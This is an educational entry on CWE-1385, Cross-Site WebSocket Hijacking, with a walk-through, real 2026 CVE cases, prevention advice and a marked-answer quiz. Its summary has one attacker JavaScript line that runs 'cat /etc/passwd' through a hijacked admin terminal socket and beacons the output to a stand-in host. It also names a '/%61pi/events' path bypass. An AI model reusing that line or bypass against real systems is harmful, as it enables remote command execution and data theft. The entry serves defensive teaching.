<!--
  Sources:
  https://cwe.mitre.org/data/definitions/1385.html (CWE-1385 Missing Origin Validation in WebSockets)
  https://christian-schneider.net/CrossSiteWebSocketHijacking.html (Christian Schneider, 2013: coined "Cross-Site WebSocket Hijacking", handshake carries cookies, no same-origin protection)
  https://portswigger.net/web-security/websockets/cross-site-websocket-hijacking (CSWSH explained as CSRF on the handshake with two-way interaction; SameSite and CSRF token defenses)
  https://cheatsheetseries.owasp.org/cheatsheets/WebSocket_Security_Cheat_Sheet.html (validate Origin against an allowlist, authenticate the connection, authorize each message)
  https://www.rfc-editor.org/rfc/rfc6455#section-10.2 (RFC 6455 10.2: the Origin header protects against unauthorized cross-origin use by browser scripts; non-browser clients can send any Origin)
  https://github.com/0xJacky/nginx-ui/security/advisories/GHSA-78mf-482w-62qj (CVE-2026-34403: every nginx-ui WebSocket endpoint used a gorilla/websocket Upgrader whose CheckOrigin returned true, including the terminal PTY endpoint; fixed in 2.3.5)
  https://github.com/axllent/mailpit/security/advisories/GHSA-524m-q5m7-79mm (CVE-2026-22689: Mailpit <= 1.28.1 accepted WebSocket connections from any origin; leaked broadcast events: new-mail notifications with sender, recipients and subject, mailbox statistics; fixed in 1.28.2)
  https://github.com/axllent/mailpit/security/advisories/GHSA-8r62-w5wh-fc5m (CVE-2026-67448: regression in 1.29.0-1.30.5; the origin check ran in a middleware that matched /api/ on the raw URI, so /%61pi/events skipped it; fixed in 1.30.6)
  https://github.com/dotnet/aspnetcore/blob/main/src/Middleware/WebSockets/src/WebSocketMiddleware.cs (AllowedOrigins empty or containing "*" disables the check; other origins get 403 before next())
  https://github.com/OWASP/CheatSheetSeries/blob/master/cheatsheets/WebSocket_Security_Cheat_Sheet.md (avoid tokens in URL query strings: they leak into access logs; prefer sending the token in the first message)
  https://github.com/encode/uvicorn/blob/master/uvicorn/protocols/websockets/websockets_impl.py (websocket.close before accept -> HTTP 403 from the ASGI server)
  https://learn.microsoft.com/en-us/aspnet/core/fundamentals/websockets (WebSocketOptions.AllowedOrigins: all origins allowed by default)
  https://pkg.go.dev/github.com/gorilla/websocket#Upgrader (CheckOrigin nil: reject when the Origin host differs from the Host header)
-->
# CWE-1385
order: 42
name: Missing Origin Validation in WebSockets
short: Cross-Site WebSocket Hijacking
category: Web & Requests

## Summary
A WebSocket starts life as an ordinary HTTP request: the browser sends `GET /ws` with `Upgrade: websocket`, the server answers `101 Switching Protocols`, and from then on both sides can send messages whenever they like. Two details of that handshake make this weakness possible. First, the browser attaches the user's cookies for the target site, just as it does for any other request. Second, WebSockets are **not covered by the same-origin policy or CORS**: any web page may open a socket to any server, and if the server accepts, the page can both send messages and read every reply.

What tells the server which website opened the socket is the `Origin` header the browser adds to the handshake. Page scripts can't forge it. If the server never looks at it, that is CWE-1385, and the attack is called **Cross-Site WebSocket Hijacking** (CSWSH).

A walk-through: Alice is logged in to `admin.example.com`, whose live console uses `wss://admin.example.com/ws/terminal`. She opens Mallory's `cute-cats.example`, which runs:

`const ws = new WebSocket("wss://admin.example.com/ws/terminal"); ws.onopen = () => ws.send("cat /etc/passwd"); ws.onmessage = e => navigator.sendBeacon("https://cute-cats.example/loot", e.data);`

The handshake carries Alice's session cookie and `Origin: https://cute-cats.example`. The server checks the cookie, sees a valid admin session, and upgrades. Mallory's script is now typing into Alice's terminal and reading the output. Think of it as CSRF that doesn't stop at one request: the attacker gets a live, two-way channel with the victim's identity.

Whether the cookie is sent depends on the browser and the cookie: a cross-site handshake carries cookies marked `SameSite=None`, and a browser that defaults unmarked cookies to `Lax` leaves those out. But `SameSite` is no complete defense. A sibling subdomain (`blog.example.com`) counts as the same site and gets `Lax` cookies, and many local developer tools (mail catchers, dev servers, AI agent consoles on `localhost`) have no login at all, so there is nothing for the browser to withhold.

## Impact
Everything the WebSocket can do for the logged-in user, any website the user visits can do too, and see the results: read live data feeds and chat messages, trigger actions, and on admin consoles run commands.

Real cases from 2026: in **nginx-ui** (CVE-2026-34403, fixed in 2.3.5) every WebSocket endpoint used a gorilla/websocket `Upgrader` whose `CheckOrigin` simply returned `true`. One of those endpoints is the browser-based server terminal, so a web page visited by a logged-in administrator could reach it. The mail catcher **Mailpit** (CVE-2026-22689, fixed in 1.28.2) accepted WebSocket connections from any origin, so a page a developer opened could connect to `localhost:8025` and watch new mail arrive in real time (sender, recipients and subject) along with mailbox statistics. The fix didn't last: versions 1.29.0 to 1.30.5 moved the origin check into a middleware that only looked at URLs starting with `/api/`, so a socket opened at `/%61pi/events`, which the router decodes to `/api/events`, skipped it (CVE-2026-67448, fixed in 1.30.6). The same pattern keeps appearing in local agent and dashboard tools that assume "it only listens on localhost, so only I can reach it". A browser tab is a way in.

## Prevention
- Check the `Origin` header of every WebSocket handshake against an exact allowlist of full origins (scheme, host and port), and refuse the upgrade (for example with `403`) when it doesn't match. Do this before accepting the connection, not after the first message, and in the code that performs the upgrade rather than in a separate filter that guesses from the URL which requests are WebSockets.
- Prefer the framework's built-in check: leave gorilla/websocket's `CheckOrigin` unset or make it consult the list, use Spring's `setAllowedOrigins`, ASP.NET Core's `WebSocketOptions.AllowedOrigins`. Never write `CheckOrigin: return true` or `setAllowedOriginPatterns("*")` "to make it work", and remember that ASP.NET Core allows every origin while `AllowedOrigins` is empty or contains `"*"`.
- Compare whole strings. `origin.contains("localhost")` also accepts `https://localhost.evil.example`, and `endsWith("example.com")` accepts `https://evilexample.com`. Don't allow the `null` origin either.
- Local tools are not exempt: a server bound to `127.0.0.1` is reachable from every page the user opens in a browser on that machine. Check the origin and require a token.
- Don't rely on cookies alone to authenticate the socket. A short-lived ticket fetched with a normal same-origin request and sent in the first message is something a foreign page can't obtain. Avoid putting it in the URL, where it ends up in access logs; if you must, make it single-use and expire within seconds. Session cookies should still be `SameSite=Lax` or `Strict` where possible.
- The `Origin` check stops other *websites*, not other *programs*: a script outside the browser can send any `Origin` it likes. Keep authenticating the connection and authorizing each message as you would any API call.

## Quiz
Q: Why can a script on `evil.example` read the messages of a WebSocket opened to `app.example.com`, when `fetch` to the same server would be blocked from reading the reply?
- [ ] Because WebSockets are encrypted end to end
- [x] Because WebSockets aren't subject to the same-origin policy or CORS; once the server accepts the handshake, the page can read and send freely
- [ ] Because the browser strips cookies from WebSocket handshakes
- [ ] Because WebSocket servers always send `Access-Control-Allow-Origin: *`
> For `fetch`, the browser withholds the response unless CORS headers allow the calling origin. WebSockets have no such step: the browser only sends the `Origin` header and leaves the decision to the server. If the server doesn't check it, the page gets a full two-way channel. Encryption protects the connection from the network, not from the page that opened it, and cookies *are* sent with the handshake.

Q: A developer's tool runs a WebSocket server on `ws://127.0.0.1:9000` with no login, reasoning that only processes on the same machine can reach it. What's the flaw?
- [ ] There is none; browsers can't connect to `127.0.0.1`
- [ ] Only other users on the same machine could connect
- [x] Any web page the developer opens runs in a browser on that machine and can open a socket to `127.0.0.1:9000` unless the server checks the `Origin`
- [ ] The flaw is only that the server uses `ws://` instead of `wss://`
> Binding to loopback keeps out other computers, but the browser is a local process that runs code from every site you visit. That's exactly how the Mailpit and similar CVEs were exploitable. Some browsers are starting to ask before a public site reaches local addresses, but the server must still check the origin and require a token. Switching to `wss://` changes nothing here.

Q: A WebSocket server allows the handshake when `origin.includes("app.example.com")`. Which origin gets in that shouldn't?
- [ ] `https://app.example.com`
- [x] `https://app.example.com.attacker.net`
- [ ] `http://localhost:3000` in production
- [ ] No other origin can get in
> Anyone can register `attacker.net` and create the subdomain `app.example.com.attacker.net`, which contains the trusted string. `https://app.example.com` is the intended origin, and `http://localhost:3000` doesn't contain the string at all. Compare the full origin for equality against a list instead.

Q: Your WebSocket endpoint now rejects every handshake whose `Origin` isn't `https://app.example.com`. Does that mean only your front end can ever connect?
- [ ] Yes, because the `Origin` header is signed by the browser
- [ ] Yes, because the TLS certificate pins the client
- [x] No, a non-browser client such as a script with a WebSocket library can send any `Origin` it likes, so the endpoint still needs authentication and authorization
- [ ] No, because browsers don't send `Origin` on WebSocket handshakes
> Browsers always send a truthful `Origin` that page scripts can't change, which is why the check stops cross-site attacks through a victim's browser. An attacker attacking *your server directly* from their own program can set any header. So the origin check is one control, and verifying who the user is and what they may do on each message is another. You need both.

Q: In a CSWSH attack, what does the attacker get that a classic CSRF attack doesn't give them?
- [ ] The victim's password
- [ ] The ability to send requests with the victim's cookies
- [x] A live two-way channel: they can send many messages as the victim and read every response
- [ ] The ability to bypass TLS
> Classic CSRF fires off requests with the victim's cookies but can't read the answers. Once a hijacked WebSocket is open, the attacker's page can keep sending commands and read everything the server pushes back, such as private messages, live data or terminal output. Neither attack reveals the password or affects TLS.
